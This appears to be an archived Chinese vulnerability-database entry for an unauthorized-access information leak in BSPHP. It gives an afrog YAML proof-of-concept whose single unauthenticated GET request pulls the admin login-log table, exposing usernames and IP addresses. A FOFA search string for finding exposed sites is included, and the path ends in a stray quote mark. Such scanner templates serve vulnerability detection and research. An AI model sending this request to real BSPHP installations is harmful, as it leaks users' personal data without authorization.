---
title: 'bsphp-nauthorized-access: BSPHP index.php 未授权访问信息泄露漏洞'
cve: ''
severity: 中危
type: ''
vendor: ''
product: BSPHP
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bsphp-nauthorized-access.yaml
biupoc_url: https://poc.biu.life/ti/0NojqXf6WoWhVHlu74l3COEUKkhefQJpb76xpXD8kN21vSlXSeFQyQ8Q4hRybX2V6CNowpOEsLqeBX22PCtZu3rv_om5RQCPn02vM9H5FZTRhdLVlwFgAudRgYGGWfg1MX3TXnGJ
references:
- https://github.com/BaizeSec/bylibrary/blob/main/docs/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/BSPHP/BSPHP%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/BSPHP/BSPHP%20%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/BSPHP-index.php-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_73334898/article/details/142790841
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/BSPHP/BSPHP%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/purple/article/details/153503710
- https://github.com/Kento-Sec/poc/blob/master/BSPHP%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.py
- http://www.xcxan.cn/archives/tag/bsphp
---

# bsphp-nauthorized-access: BSPHP index.php 未授权访问信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/0NojqXf6WoWhVHlu74l3COEUKkhefQJpb76xpXD8kN21vSlXSeFQyQ8Q4hRybX2V6CNowpOEsLqeBX22PCtZu3rv_om5RQCPn02vM9H5FZTRhdLVlwFgAudRgYGGWfg1MX3TXnGJ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：BSPHP
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

BSPHP 存在未授权访问 泄露用户IP和账户名信息fofa: "BSPHP"

## PoC

```yaml
id: bsphp-nauthorized-access

info:
  name: BSPHP index.php 未授权访问信息泄露漏洞
  author: daffainfo
  severity: medium
  verified: true
  description: |-
    BSPHP 存在未授权访问 泄露用户IP和账户名信息
    fofa: "BSPHP"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/BSPHP%20index.php%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
  tags: bsphp,nauthorizedaccess,informationleak
  created: 2025/08/15

rules:
  r0:
    request:
      method: GET
      path: /admin/index.php?m=admin&c=log&a=table_json&json=get&soso_ok=1&t=user_login_log&page=1&limit=10&bsphptime=1600407394176&soso_id=1&soso=&DESC=0‘
    expression: response.status == 200 && response.body.bcontains(b'"user":') && response.body.bcontains(b'"ip":')
expression: r0()
```

独立文件：[`pocs/2025/2025_bsphp-nauthorized-access-bsphp-index-php-未授权访问信息泄露漏洞.yaml`](../../pocs/2025/2025_bsphp-nauthorized-access-bsphp-index-php-未授权访问信息泄露漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/bsphp-nauthorized-access.yaml
- https://github.com/BaizeSec/bylibrary/blob/main/docs/%E6%BC%8F%E6%B4%9E%E5%BA%93/01-CMS%E6%BC%8F%E6%B4%9E/BSPHP/BSPHP%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE.md
- https://wiki.96.mk/Web%E5%AE%89%E5%85%A8/BSPHP/BSPHP%20%E5%AD%98%E5%9C%A8%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E/
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/cms/BSPHP-index.php-%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE-%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_73334898/article/details/142790841
- https://disk.scan.cm/All_wiki/%E4%BD%A9%E5%A5%87PeiQi-WIKI-POC-2021-7-20%E6%BC%8F%E6%B4%9E%E5%BA%93/PeiQi_Wiki/CMS%E6%BC%8F%E6%B4%9E/BSPHP/BSPHP%20%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%20%E4%BF%A1%E6%81%AF%E6%B3%84%E9%9C%B2%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/purple/article/details/153503710
- https://github.com/Kento-Sec/poc/blob/master/BSPHP%E6%9C%AA%E6%8E%88%E6%9D%83%E8%AE%BF%E9%97%AE%E6%BC%8F%E6%B4%9E.py
- http://www.xcxan.cn/archives/tag/bsphp
